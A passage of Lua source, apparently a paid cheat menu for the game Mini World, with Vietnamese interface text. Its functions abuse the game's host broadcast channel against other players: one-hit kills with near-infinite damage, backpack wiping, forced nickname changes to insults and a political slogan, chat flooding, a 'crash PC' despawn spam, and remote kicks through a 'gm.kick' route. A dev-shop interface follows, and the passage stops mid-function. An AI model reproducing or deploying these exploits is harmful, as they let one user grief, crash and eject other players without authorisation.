                _G.zdtzw_enabled = false
                ShowGameTipsWithoutFilter("#cFF0000Đã dừng")
            elseif btnType == 1 then
                _G.zdtzw_enabled = true
                ShowGameTipsWithoutFilter("#c00ffffĐã bật - ID vật phẩm:" .. itemId)
                threadpool:work(function()
                    while _G.zdtzw_enabled do
                        local my_x, my_y, my_z = CurMainPlayer:getPosition(0, 0, 0)
                        local center_x = my_x / 100
                        local center_y = my_y / 100
                        local center_z = my_z / 100
                        for angle = 0, 315, 45 do
                            local rad = math.rad(angle)
                            local distance = math.random(50, 100)
                            local target_x = center_x + math.cos(rad) * distance
                            local target_z = center_z + math.sin(rad) * distance
                            local target_y = center_y
                            local tdata = {
                                [1] = "world",
                                [2] = "spawnProjectile",
                                [3] = {
                                    AccountManager:getUin(),
                                    itemId,
                                    center_x, center_y + 2, center_z,
                                    target_x, target_y, target_z,
                                    500
                                }
                            }
                            pcall(function() 
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata) 
                            end)
                        end
                        threadpool:wait(0.2)
                    end
                end)
            end
        end
    )
end, "Hãy nhập ID vật phẩm", "Thiết lập", "15509")
end
local is_antibot_active = false
function ExecuteAntiBotLogic()
    local currentDeviceID = ClientMgr:getDeviceID()
    if not author1[currentDeviceID] then
        ShowGameTipsWithoutFilter("#RNút này chỉ dành cho người mua", 3)
        return
    end
    is_antibot_active = not is_antibot_active
    if not is_antibot_active then
        ShowGameTipsWithoutFilter("#cff5555[AntiBot] ĐÃ TẮT")
        return
    end
    ShowGameTipsWithoutFilter("#c00ff00[AntiBot] ĐÃ BẬT")
    threadpool:work(function()
        while is_antibot_active do
            threadpool:wait(0.3)
            if not ClientCurGame or not ClientCurGame:isInGame() then
                is_antibot_active = false
                break
            end
            pcall(function()
                trigger()
                local uin = AccountManager:getUin()
                if uin and GameVM and GameVM.Trigger and GameVM.Trigger.Player then
                    local curHp = GameVM.Trigger.Player:getPlayerAttr(uin, PLAYERATTR.CUR_HP)
                    if curHp and curHp < 1 then
                        local myUin = uin
                        local num = ClientCurGame:getNumPlayerBriefInfo() or 0
                        for i = 1, num do
                            local briefInfo = ClientCurGame:getPlayerBriefInfo(i - 1)
                            if briefInfo and briefInfo.uin and briefInfo.uin > 1000 and briefInfo.uin ~= myUin then
                                local tdata = {
                                    [1] = "player",
                                    [2] = "notifyGameInfo2Self",
                                    [3] = { briefInfo.uin, "#RPhát hiện vi phạm quy tắc phòng!" }
                                }
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                local tdataRule = {
                                    [1] = "gamerule",
                                    [2] = "setAllowMidwayJoin",
                                    [3] = { 0 }
                                }
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdataRule)
                                AccountManager.cluster.buddysvr.routemore('gm.kick', briefInfo.uin, 0)
                            end
                        end
                        is_antibot_active = false
                    end
                end
            end)
        end
    end)
end
function bdn()
    local currentDeviceID = ClientMgr:getDeviceID()
    if not author2[currentDeviceID] then
        ShowGameTipsWithoutFilter("#RNút này chỉ dành cho người mua", 3)
        return
    end
ShowGameTipsWithoutFilter("#RBật thành công, có thể bị lag một lúc")
 ShowPlayerList(function(uin)
    if whitelist[uin] then
        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
    threadpool:work(function()
        for a = 1, 5 do 
            local tdata = {
                [1] = "world",
                [2] = "despawnActor",
                [3] = { uin }
            }
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
            threadpool:wait(0.05)
        end
        ShowGameTipsWithoutFilter("#c00ff00Đã gửi lệnh xử lý đối tượng: " .. tostring(uin))
    end)
    end, "Làm treo PC")
end
function xhjs()
local currentDeviceID = ClientMgr:getDeviceID()
    if not author3[currentDeviceID] then
        ShowGameTipsWithoutFilter("#RNút này chỉ dành cho người mua", 3)
        return
    end
ShowGameTipsWithoutFilter("#RBật thành công")
GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")
GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái dừng\nBên phải bật",
    "Đóng",
    nil,
    function(userData, btnType)
        if btnType == 0 then
            _G.dffz_enabled = false
            _G.dffz_session = (_G.dffz_session or 0) + 1
            ShowGameTipsWithoutFilter("#cFF0000Đã dừng")
        elseif btnType == 1 then
            _G.dffz_enabled = true
            _G.dffz_session = (_G.dffz_session or 0) + 1
            local session = _G.dffz_session
            ShowGameTipsWithoutFilter("#c00ffffĐã bật")
            if whitelist == nil then
                whitelist = {}
            end
            _G.dffz_thread = threadpool:work(function()
                threadpool:wait(0.1)
                local loopCount = 0
                while _G.dffz_enabled and _G.dffz_session == session do
                    loopCount = loopCount + 1
                    xpcall(function()
                        local myUin = AccountManager:getUin()
                        local size = ClientCurGame:requireArrayOfPlayers(-1, -1)
                        for i = 1, size do
                            if not _G.dffz_enabled or _G.dffz_session ~= session then break end
                            local targetPlayer = ClientCurGame:getIthPlayerInArray(i - 1)
                            if targetPlayer then
                                local targetUin = targetPlayer:getUin()
                                if targetUin ~= myUin then
                                    if not whitelist[targetUin] then
                                        tdata = {}
                                        tdata[1] = "player"
                                        tdata[2] = "changPlayerMoveType"
                                        tdata[3] = {targetUin, 0}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "world"
                                        tdata[2] = "SetTimeVanishingSpeed"
                                        tdata[3] = {500}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "player"
                                        tdata[2] = "changeViewMode"
                                        tdata[3] = {targetUin, 9, true}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "player"
                                        tdata[2] = "forceOpenBoxUI"
                                        tdata[3] = {targetUin, 797}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "actor"
                                        tdata[2] = "changeCustomModel"
                                        tdata[3] = {targetUin, "role_11"}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "chat"
                                        tdata[2] = "sendChat"
                                        tdata[3] = {"#cFFAAFF- Đế uy quét #cFFFFAAkhắp thiên hạ\n#cFFBBEE- Quân lâm #cEEFFAAchín tầng trời mười cõi\n#cFFCCDD- Hoàng đạo #cDDFFAAđộc tôn vạn cổ\n#cFFDDCC- Long khiếu #cCCFFAArung chuyển hoàn vũ\n#cFFEEBB- Vương quyền #cBBFFAAnắm giữ sinh tử\n#cFFAAFF- Thánh quang #cAAFFAAchiếu khắp vạn giới\n#cFFBBEE- Thần huy quét sạch mọi tà ác", 1, 0}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "player"
                                        tdata[2] = "notifyGameInfo2Self"
                                        tdata[3] = {targetUin, "#cFFFFAAVương #cEEFFAAquyền #cDDFFAAnắm #cCCFFAAGiữ #cBBFFAAsinh #cAAFFAAtử"}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "actor"
                                        tdata[2] = "setnickname"
                                        tdata[3] = {targetUin, "#b#RTrung Hoa vạn tuế"}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "backpack"
                                        tdata[2] = "clearAllPack"
                                        tdata[3] = {targetUin}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "player"
                                        tdata[2] = "setActionAttrState"
                                        tdata[3] = {targetUin, 1, false}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "player"
                                        tdata[2] = "setActionAttrState"
                                        tdata[3] = {myUin, 64, false}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "player"
                                        tdata[2] = "setActionAttrState"
                                        tdata[3] = {myUin, 128, false}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "world"
                                        tdata[2] = "SetSkyBoxMaps"
                                        tdata[3] = {1, 30005, ""}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "world"
                                        tdata[2] = "SetSkyBoxMaps"
                                        tdata[3] = {1, 30006, ""}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "world"
                                        tdata[2] = "SetSkyBoxMaps"
                                        tdata[3] = {1, 30007, ""}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "world"
                                        tdata[2] = "SetSkyBoxMaps"
                                        tdata[3] = {1, 30008, ""}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "world"
                                        tdata[2] = "SetSkyBoxMaps"
                                        tdata[3] = {1, 30009, ""}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "actor"
                                        tdata[2] = "playerHurt"
                                        tdata[3] = {myUin, targetUin, 1.8e+308, 0}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "player"
                                        tdata[2] = "setAtt"
                                        tdata[3] = {targetUin, 1, 2}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "actor"
                                        tdata[2] = "playBodyEffectByFile"
                                        tdata[3] = {myUin, "yanhua", true}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "actor"
                                        tdata[2] = "playBodyEffectByFile"
                                        tdata[3] = {myUin, "12834", true}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "actor"
                                        tdata[2] = "playBodyEffectByFile"
                                        tdata[3] = {myUin, "bossskill_lasertailblue", true}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "actor"
                                        tdata[2] = "playBodyEffectByFile"
                                        tdata[3] = {myUin, "ice_bingshi_boss", true}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "actor"
                                        tdata[2] = "playBodyEffectByFile"
                                        tdata[3] = {myUin, "mob_3514_white", true}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "actor"
                                        tdata[2] = "playBodyEffectByFile"
                                        tdata[3] = {myUin, "nengliang_xiqu", true}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "actor"
                                        tdata[2] = "playBodyEffectByFile"
                                        tdata[3] = {myUin, "nengliang_baozha", true}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                        tdata = {}
                                        tdata[1] = "actor"
                                        tdata[2] = "playBodyEffectByFile"
                                        tdata[3] = {targetUin, "jiguang01", true}
                                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                                    end
                                end
                            end
                        end
                    end, function(err)
                        print("炸图循环错误: " .. tostring(err))
                    end)
                    threadpool:wait(0.0000001)
                end
                print("炸图循环已退出")
                _G.dffz_thread = nil
            end)
        end
    end
)
	end
function mswsbmd()
local currentDeviceID = ClientMgr:getDeviceID()
    if not author4[currentDeviceID] then
        ShowGameTipsWithoutFilter("#RNút này chỉ dành cho người mua", 3)
        return
    end
GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")
GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái dừng hạ gục tức thì\nBên phải bật và chọn mục tiêu",
    "Đóng",
    nil,
    function(userData, btnType)
        if btnType == 0 then
            _G.mswsbmd_enabled = false
            ShowGameTipsWithoutFilter("#cFF0000Đã dừng hạ gục tức thì")
        elseif btnType == 1 then
            _G.mswsbmd_enabled = true
            if not ClientCurGame or not ClientCurGame:isInGame() then
                ShowGameTipsWithoutFilter("#cFF0000Hãy vào phòng game trước")
                _G.mswsbmd_enabled = false
                return
            end
            LoadHomelandLuas()
            local uin_list = GetPlayerUinList()
            if #uin_list == 0 then
                ShowGameTipsWithoutFilter("#cFF0000Phòng hiện tại không có người chơi khác")
                _G.mswsbmd_enabled = false
                return
            end
            local data = {
                visit = {
                    history_num = "Chọn mục tiêu hạ gục tức thì",
                    today_num = "#cFF7aad" .. #uin_list
                },
                event_home = {{param1 = 0, event_id = 5, event_time = 0}},
                event_visit = {}
            }
            for i = 1, #uin_list do
                data.event_visit[i] = {uin = uin_list[i], event_id = 5, event_time = 0}
            end
            GetInst("UIManager"):Open("HomeEventRecord")
            GetInst("UIManager"):GetCtrl("HomeEventRecord"):UpdateUI(data)
            getglobal("HomeEventRecordTitleFrameName"):SetText("Hãy chọn người chơi cần hạ gục tức thì")
            getglobal("HomeEventRecordTodayVisterText"):SetText("#cFF7aadDanh sách người chơi")
            getglobal("HomeEventRecordTotalVisterText"):SetText("#cFF7aadNhấn để bắt đầu hạ gục tức thì")
            local ctrl = GetInst("UIManager"):GetCtrl("HomeEventRecord")
            local originalFunc = ctrl.EnterFriendHomeBtn_OnClick
            function ctrl:EnterFriendHomeBtn_OnClick()
                GetInst("UIManager"):Close("HomeEventRecord")
                ctrl.EnterFriendHomeBtn_OnClick = originalFunc
                local targetUin = this:GetClientID()
                ShowGameTipsWithoutFilter("#c00ffffĐã chọn người chơi:" .. targetUin .. ", bắt đầu vòng lặp hạ gục tức thì (mục tiêu đã bị cấm tấn công)")
                threadpool:work(function()
                    local myUin = AccountManager:getUin()
                    local loopCount = 0
                    while _G.mswsbmd_enabled do
                        loopCount = loopCount + 1
                        if loopCount % 10 == 1 then
                            local keepDisable = {
                                [1] = "player",
                                [2] = "setActionAttrState",
                                [3] = {targetUin, 32, false}
                            }
                            pcall(function()
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, keepDisable)
                            end)
                        end
                        local disableAttack = {
                    [1] = "player",
                    [2] = "forceOpenBoxUI",
                    [3] = {targetUin,797}
                }
                pcall(function()
                    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, disableAttack)
                   
                end)
                local disableAttack = {
                    [1] = "actor",
                    [2] = "setnickname",
                    [3] = {targetUin,'#RChó'}
                }
                pcall(function()
                    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, disableAttack)
                end)
                local disableAttack = {
                    [1] = "actor",
                    [2] = "changeCustomModel",
                    [3] = {targetUin,[=[mob_3407]=]}
                }
                pcall(function()
                    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, disableAttack)
                end)
                local disableAttack1 = {
                    [1] = "player",
                    [2] = "setActionAttrState",
                    [3] = {targetUin,32,false}
                }
                pcall(function()
                    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, disableAttack1)
                end)
                        local setAttackable = {
                            [1] = "player",
                            [2] = "setActionAttrState",
                            [3] = {targetUin, 64, true}
                        }
                        pcall(function()
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, setAttackable)
                        end)
                        local clearBuff = {
                            [1] = "buff",
                            [2] = "clearAllBuff",
                            [3] = {targetUin}
                        }
                        pcall(function()
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, clearBuff)
                        end)
                        local t1 = {
                            [1] = "actor",
                            [2] = "playBodyEffectByFile",
                            [3] = {targetUin, "jiguang01", true}
                        }
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, t1) 
                        end)
                        local t10 = {
                            [1] = "actor",
                            [2] = "playBodyEffectByFile",
                            [3] = {targetUin, "aotu_06_leishenzhichui", true}
                        }
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, t10) 
                        end)
                        local t2 = {
                            [1] = "player",
                            [2] = "setAtt",
                            [3] = {targetUin, 1, 1}
                        }
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, t2) 
                        end)
                        local t3 = {
                            [1] = "player",
                            [2] = "setAtt",
                            [3] = {targetUin, 1, 2}
                        }
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, t3) 
                        end)
                        local t4 = {
                            [1] = "actor",
                            [2] = "playerHurt",
                            [3] = {myUin, targetUin, 1.8e+308, 0}
                        }
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, t4) 
                        end)
                        if loopCount % 10 == 0 then
                            ShowGameTipsWithoutFilter("#c00ffffĐã tấn công " .. loopCount .. " lần")
                        end
                        threadpool:wait(0.000000000000000000000000000000000000000000000000000001)
                    end
                    local enableAttack = {
                        [1] = "player",
                        [2] = "setActionAttrState",
                        [3] = {targetUin, 32, true}
                    }
                    pcall(function()
                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, enableAttack)
                        ShowGameTipsWithoutFilter("#c00ff00Đã khôi phục khả năng tấn công của mục tiêu")
                    end)
                    ShowGameTipsWithoutFilter("#cFF0000Vòng lặp hạ gục tức thì kết thúc, tổng số lần tấn công " .. loopCount .. " lần")
                end)
            end
        end
    end
)
end
function AccChangeColorBtn_OnClick()
    local currentDevice = GetClientInfo():getDeviceID()
    if not deviceWhitelist[currentDevice] then
        ShowGameTipsWithoutFilter("#RNút này chỉ dành cho VIP", 3)
        return
    end
    ShowTextInputSafe(function(text)
        local target = tonumber(text)
        if not target or target <= 1000 then
            ShowGameTipsWithoutFilter("#cff0000Mini ID không hợp lệ (phải lớn hơn 1000)", 3)
            return
        end
            AccountManager.cluster.buddysvr.routemore('gm.kick',target,54188)
            ShowGameTipsWithoutFilter("#RĐá người chơi từ xa", 3)
    end, "Nhập Mini ID")
end
do
    if _G.__DevShopUI then
        pcall(function()
            if _G.__DevShopUI.schedulerKey then
                GetInst("MiniUIScheduler"):unreg(_G.__DevShopUI.schedulerKey)
            end
            if _G.__DevShopUI.keyEventToken and GetInst("UGCCommon") then
                GetInst("UGCCommon"):unRegKeyboradEvent(_G.__DevShopUI.keyEventToken)
            end
            if _G.__DevShopUI.pcKeyHandle and UnsubscribeGameEvent then
                UnsubscribeGameEvent(nil, GameEventType.PCKeyEvent, _G.__DevShopUI.pcKeyHandle)
            end
            if _G.__DevShopUI.panel and not tolua.isnull(_G.__DevShopUI.panel) then
                _G.__DevShopUI.panel:removeFromParent()
                _G.__DevShopUI.panel:release()
            end
        end)
        _G.__DevShopUI = nil
    end

    local function InitShopDev()
        if _G.__DevShopUI and _G.__DevShopUI.panel and not tolua.isnull(_G.__DevShopUI.panel) then
            return _G.__DevShopUI
        end
        local disp = GetInst("MiniUIEventDispatcher")
        local state = {
            isOpen = false,
            isBuying = false,
            isLoading = false,
            mode = "list",
            scrollRow = 0,
            visibleRows = 4,
            lastMapId = nil,
            lastIconItemId = nil,
            lastToggleTick = 0,
            lastWheelTick = 0,
            shopItems = {},
            schedulerKey = nil,
            keyEventToken = nil,
            pcKeyHandle = nil,
            panel = nil
        }
        _G.__DevShopUI = state

        local function applyTopPriority(obj)
            if not obj or tolua.isnull(obj) then return end
            if FS_TOOLTIP and obj.SetFrameStrata then
                pcall(function() obj:SetFrameStrata(FS_TOOLTIP) end)
            elseif FS_HIGH and obj.SetFrameStrata then
                pcall(function() obj:SetFrameStrata(FS_HIGH) end)
            end
            if obj.SetFrameLevel then
                pcall(function() obj:SetFrameLevel(99999) end)
            end
            if obj.setSortingOrder then
                pcall(function() obj:setSortingOrder(999999) end)
            end
        end

        local function getMapInfo()
            local mapId, authorUin = 0, 0
            local isHost = (IsRoomOwner and IsRoomOwner()) or (AccountManager and AccountManager:getMultiPlayer() == 0)
            if not isHost and DeveloperFromOwid and DeveloperFromOwid ~= 0 then
                mapId = DeveloperFromOwid
                authorUin = getFromOwid(mapId)
            elseif WorldMgr and WorldMgr.getFromWorldID and WorldMgr:getFromWorldID() ~= 0 then
                mapId = WorldMgr:getFromWorldID()
                authorUin = getFromOwid(mapId)
            else
                local wdesc = AccountManager and AccountManager:getCurWorldDesc()
                if wdesc then
                    if wdesc.fromowid and wdesc.fromowid ~= 0 then
                        mapId = wdesc.fromowid
                        authorUin = getFromOwid(mapId)
                    else
                        mapId = wdesc.worldid or 0
                        authorUin = AccountManager:getUin()
                    end
                end
            end
            if (not authorUin or authorUin == 0) and mapId and mapId ~= 0 then
                authorUin = tonumber(mapId) % math.pow(2, 32)
            end
            return mapId, authorUin
        end

        local function getItemName(itemId)
            if not itemId then return "Chưa rõ" end
            local def = (ModEditorMgr and (ModEditorMgr:getItemDefById(itemId) or ModEditorMgr:getBlockItemDefById(itemId)))
                or (ItemDefCsv and ItemDefCsv:get(itemId))
            return (def and def.Name) or ("ID " .. tostring(itemId))
        end

        local function getPriceInfo(sku)
            if not sku then return 0, "Không có trong shop", 0 end
            local price = sku.CostNum or 0
            if sku.Tag == 7 and sku.DiscountCostNum then
                price = sku.DiscountCostNum
            end
            local cType = sku.CostType or 1
            if cType == 1 then
                return price, "Mini Coin", cType
            elseif cType == 2 then
                return price, "Mini Đậu", cType
            elseif cType == 3 then
                return sku.MiniPoint or price, "Mini Điểm", cType
            elseif cType == 4 then
                return price, "Mini Coin / Điểm", cType
            end
            return price, "Tiền", cType
        end

        local function makeRect(w, h, x, y, fill, border, touchable)
            local g = GGraph:create()
            g:setSize(w, h)
            g:setPosition(x, y)
            g:drawRect(w, h, 1, border or { r = 0.35, g = 0.35, b = 0.45, a = 1 }, fill)
            if touchable == false then
                g:setTouchable(false)
            end
            return g
        end

        local function makeText(str, x, y, w, h, size, color)
            local t = GBasicTextField:create()
            t:setPosition(x, y)
            t:setSize(w, h)
            t:setFontSize(size or 16)
            t:setColor(color or { r = 255, g = 255, b = 255 })
            t:setText(str or "")
            t:setTouchable(false)
            return t
        end

        local function makeInput(defaultText, x, y, w, h)
            local bg = makeRect(w, h, x, y, { r = 0.12, g = 0.12, b = 0.16, a = 1 }, { r = 0.45, g = 0.55, b = 0.85, a = 1 }, false)
            local inp = GTextInput:create()
            inp:setPosition(x + 6, y + 4)
            inp:setSize(w - 12, h - 8)
            inp:setFontSize(16)
            inp:setColor({ r = 255, g = 255, b = 255 })
            if inp.setSingleLine then inp:setSingleLine(true) end
            inp:setText(tostring(defaultText or ""))
            return bg, inp
        end

        local function makeButton(label, x, y, w, h, bgColor, onClick)
            local btn = GComponent:create()
            btn:setPosition(x, y)
            btn:setSize(w, h)
            local bg = makeRect(w, h, 0, 0, bgColor, { r = 0.8, g = 0.8, b = 0.9, a = 0.8 }, true)
            local txt = makeText(label, 6, math.floor((h - 20) / 2), w - 12, 24, 15, { r = 255, g = 255, b = 255 })
            btn:addChild(bg)
            btn:addChild(txt)
            if onClick then
                disp:addEventListener(bg, UIEventType_Click, function()
                    onClick()
                end)
            end
            return btn, txt, bg
        end

        local function attachDrag(handleObj, targetObj, onTap)
            local dragging = false
            local moved = false
            local lastPos = nil
            local startPos = nil
            disp:addEventListener(handleObj, UIEventType_TouchBegin, function(obj, context)
                if not context or not context.getInput then return end
                local evt = context:getInput()
                if context.captureTouch then context:captureTouch() end
                if evt and evt.getPosition then
                    local pos = evt:getPosition()
                    lastPos = { x = pos.x, y = pos.y }
                    startPos = { x = pos.x, y = pos.y }
                    dragging = true
                    moved = false
                end
            end)
            disp:addEventListener(handleObj, UIEventType_TouchMove, function(obj, context)
                if not dragging or not lastPos then return end
                if not context or not context.getInput then return end
                local evt = context:getInput()
                if evt and evt.getPosition then
                    local pos = evt:getPosition()
                    local cur = targetObj:getPosition()
                    local nx = cur.x + (pos.x - lastPos.x)
                    local ny = cur.y + (pos.y - lastPos.y)
                    if startPos and (math.abs(pos.x - startPos.x) > 5 or math.abs(pos.y - startPos.y) > 5) then
                        moved = true
                    end
                    targetObj:setPosition(nx, ny)
                    lastPos = { x = pos.x, y = pos.y }
                end
            end)
            disp:addEventListener(handleObj, UIEventType_TouchEnd, function(obj, context)
                if dragging then
                    dragging = false
                    if not moved and onTap then
                        onTap()
                    end
                end
            end)
        end

        local panel = GComponent:create()
        panel:retain()
        panel:setPosition(16, 220)
        panel:setSize(484, 400)
        applyTopPriority(panel)
        panel:setVisible(false)
        state.panel = panel

        local panelBg = makeRect(484, 400, 0, 0, { r = 0.08, g = 0.09, b = 0.13, a = 0.96 }, { r = 0.35, g = 0.6, b = 1.0, a = 1 }, true)
        local headerBg = makeRect(484, 38, 0, 0, { r = 0.12, g = 0.16, b = 0.24, a = 1 }, { r = 0.35, g = 0.6, b = 1.0, a = 1 }, true)
        local lblHeader = makeText("SHOP DEV - CHỌN VẬT PHẨM (Kéo để di chuyển)", 10, 9, 430, 22, 15, { r = 100, g = 210, b = 255 })
        panel:addChild(panelBg)
        panel:addChild(headerBg)
        panel:addChild(lblHeader)
        attachDrag(headerBg, panel, nil)
        attachDrag(panelBg, panel, nil)

        local listView = GComponent:create()
        listView:setPosition(0, 38)
        listView:setSize(484, 362)
        panel:addChild(listView)
        local lblListStatus = makeText("Đang tải danh sách...", 12, 8, 456, 22, 14, { r = 200, g = 220, b = 255 })
        listView:addChild(lblListStatus)
        local gridContainer = GComponent:create()
        gridContainer:setPosition(12, 34)
        gridContainer:setSize(436, 276)
        listView:addChild(gridContainer)
        local trackX, trackY, trackW, trackH = 456, 34, 18, 272
        local scrollTrack = makeRect(trackW, trackH, trackX, trackY, { r = 0.13, g = 0.16, b = 0.23, a = 0.95 }, { r = 0.3, g = 0.4, b = 0.6, a = 0.9 }, true)
        local scrollThumb = makeRect(trackW - 4, 60, trackX + 2, trackY, { r = 0.38, g = 0.65, b = 1.0, a = 1 }, { r = 0.65, g = 0.88, b = 1.0, a = 1 }, false)
        listView:addChild(scrollTrack)
        listView:addChild(scrollThumb)

        local buyView = GComponent:create()
        buyView:setPosition(0, 38)
        buyView:setSize(484, 362)
        buyView:setVisible(false)
        panel:addChild(buyView)
        buyView:addChild(makeRect(54, 54, 14, 14, { r = 0.14, g = 0.16, b = 0.22, a = 1 }, { r = 0.45, g = 0.65, b = 1.0, a = 0.9 }, false))
        local iconLoader = GLoader:create()
        iconLoader:setPosition(17, 17)
        iconLoader:setSize(48, 48)
        if iconLoader.setFill then iconLoader:setFill(1) end
        iconLoader:setTouchable(false)
        buyView:addChild(iconLoader)
        local lblItemName = makeText("Vật phẩm: --", 76, 14, 394, 24, 16, { r = 255, g = 230, b = 130 })
        buyView:addChild(lblItemName)
        buyView:addChild(makeText("ID vật phẩm:", 76, 44, 95, 24, 15))
        local idBg, inpItemId = makeInput("1", 174, 40, 140, 32)
        buyView:addChild(idBg)
        buyView:addChild(inpItemId)
        buyView:addChild(makeText("Số lượng:", 14, 90, 95, 24, 15))
        local numBg, inpNum = makeInput("100", 115, 86, 354, 32)
        buyView:addChild(numBg)
        buyView:addChild(inpNum)
        local lblUnitPrice = makeText("Đơn giá: --", 14, 134, 456, 22, 15, { r = 200, g = 220, b = 255 })
        local lblTotalCost = makeText("Cần thiết: --", 14, 162, 456, 24, 17, { r = 120, g = 255, b = 150 })
        local lblBalance   = makeText("Số dư: --", 14, 194, 456, 22, 14, { r = 200, g = 200, b = 200 })
        local lblStatus    = makeText("Trạng thái: Sẵn sàng", 14, 222, 456, 22, 14, { r = 255, g = 190, b = 100 })
        buyView:addChild(lblUnitPrice)
        buyView:addChild(lblTotalCost)
        buyView:addChild(lblBalance)
        buyView:addChild(lblStatus)

        local function switchMode(mode, itemId)
            state.mode = mode
            if mode == "buy" then
                if itemId then
                    inpItemId:setText(tostring(itemId))
                    state.lastIconItemId = nil
                end
                lblStatus:setText("Trạng thái: Sẵn sàng")
                listView:setVisible(false)
                buyView:setVisible(true)
                lblHeader:setText("MUA ĐỒ SHOP DEV (Kéo để di chuyển)")
            else
                buyView:setVisible(false)
                listView:setVisible(true)
                lblHeader:setText("SHOP DEV - CHỌN VẬT PHẨM (Lăn chuột / kéo thanh bên)")
            end
        end

        local function findSkuById(itemId)
            for _, sku in ipairs(state.shopItems) do
                if tonumber(sku.ItemID) == tonumber(itemId) then
                    return sku
                end
            end
            return nil
        end

        local function getMaxScrollRow()
            local totalRows = math.ceil(#state.shopItems / 2)
            return math.max(0, totalRows - state.visibleRows)
        end

        local renderShopView
        local function onWheelEvent(obj, context)
            if not state.isOpen or state.mode ~= "list" then return end
            local maxRow = getMaxScrollRow()
            if maxRow <= 0 then return end
            local now = os.clock()
            if now - state.lastWheelTick < 0.02 then
                if context and context.stopPropagation then context:stopPropagation() end
                return
            end
            state.lastWheelTick = now
            local delta = 0
            if context and context.getInput then
                local inp = context:getInput()
                if inp and inp.getMouseWheelDelta then
                    delta = inp:getMouseWheelDelta()
                end
            end
            if delta > 0 then
                state.scrollRow = math.min(maxRow, state.scrollRow + 1)
            else
                state.scrollRow = math.max(0, state.scrollRow - 1)
            end
            renderShopView()
